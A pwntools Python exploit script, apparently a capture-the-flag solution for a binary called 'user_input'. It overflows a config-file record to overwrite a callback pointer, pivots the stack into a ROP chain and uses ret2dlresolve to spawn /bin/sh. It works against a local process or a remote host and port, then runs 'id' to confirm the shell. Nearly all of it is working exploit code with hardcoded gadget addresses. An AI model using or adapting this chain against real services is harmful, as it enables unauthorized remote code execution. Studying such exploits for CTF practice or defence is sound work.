#!/usr/bin/env python3
# user_input - ret2dlresolve via callback pointer + stack pivot
#
# Vulnerability: read_ip_set_record() lets the config file overflow the
# 0x50-byte ip_set_record and overwrite the callback pointer at record+0x48.
# main() calls it with rdi = record and rsp still pointing at the alloca'd
# copy of our record.  Setting the callback to 0x401016 (add rsp, 8; ret)
# pivots into our record buffer as a ROP stack (full raw-byte control).
#
# Chain: read_ip_set_record(writable, 0)  <- reads a dlresolve payload from
#        stdin, then plt0 + fake reloc index -> system("/bin/sh").
from pwn import *
import sys

context.binary = elf = ELF('./user_input')
context.log_level = 'info'

POP_RDI     = 0x401933   # pop rdi ; ret
POP_RSI_R15 = 0x401931   # pop rsi ; pop r15 ; ret
RET         = 0x40101a   # ret
ADD_RSP8    = 0x401016   # add rsp, 8 ; ret   (also the pivot at the callback)
READ_RECORD = 0x40159e   # read_ip_set_record(src, fd)
PLT0        = 0x401020

DATA_ADDR = 0x404100     # writable zero page right after .bss/RW segment

dl = Ret2dlresolvePayload(elf, symbol='system', args=['/bin/sh'],
                          data_addr=DATA_ADDR)
payload = dl.payload
binsh_off = payload.find(b'/bin/sh')
if binsh_off < 0:
    binsh_off = len(payload)
    payload += b'/bin/sh\x00'
binsh_addr = DATA_ADDR + binsh_off

# ROP chain laid out inside the record buffer (offset 0 == first qword).
chain  = p64(POP_RDI) + p64(DATA_ADDR)      # 0x00
chain += p64(RET)                          # 0x10  alignment
chain += p64(POP_RSI_R15) + p64(0) + p64(0) # 0x18
chain += p64(READ_RECORD)                   # 0x30
chain += p64(ADD_RSP8)                      # 0x38  skip 0x40
chain += p64(0)                            # 0x40  (high dword is rewritten
                                           #        by the parser: keep 0)
chain += p64(ADD_RSP8)                      # 0x48  MUST equal callback ptr
chain += p64(0)                            # 0x50  skipped
chain += p64(POP_RDI) + p64(binsh_addr)     # 0x58
chain += p64(PLT0) + p64(dl.reloc_index)    # 0x68
chain += p64(0)                            # 0x78

L1 = 0x80
assert len(chain) <= L1
chain = chain.ljust(L1, b'\x00')

# file format: [u16 L1][L1 bytes][rR][u32 -> src+0x44][u16 L2]
cfg = p16(L1) + chain + b'rR' + p32(0) + p16(0)

# blob consumed by the chained read_ip_set_record() from stdin
blob = p16(len(payload)) + payload + b'XX'   # bad magic -> stop parsing


def start():
    if len(sys.argv) > 2:
        return remote(sys.argv[1], int(sys.argv[2]))
    with open('/tmp/user_input.cfg', 'wb') as f:
        f.write(cfg)
    return process(['./user_input', '/tmp/user_input.cfg'])


def main():
    p = start()
    if len(sys.argv) > 2:   # remote service reads the config from the socket
        p.send(cfg)
    p.send(blob)
    p.sendline(b'echo SHELL_OK; id; exit')
    print(p.recvall(timeout=10).decode(errors='replace'))


if __name__ == '__main__':
    main()
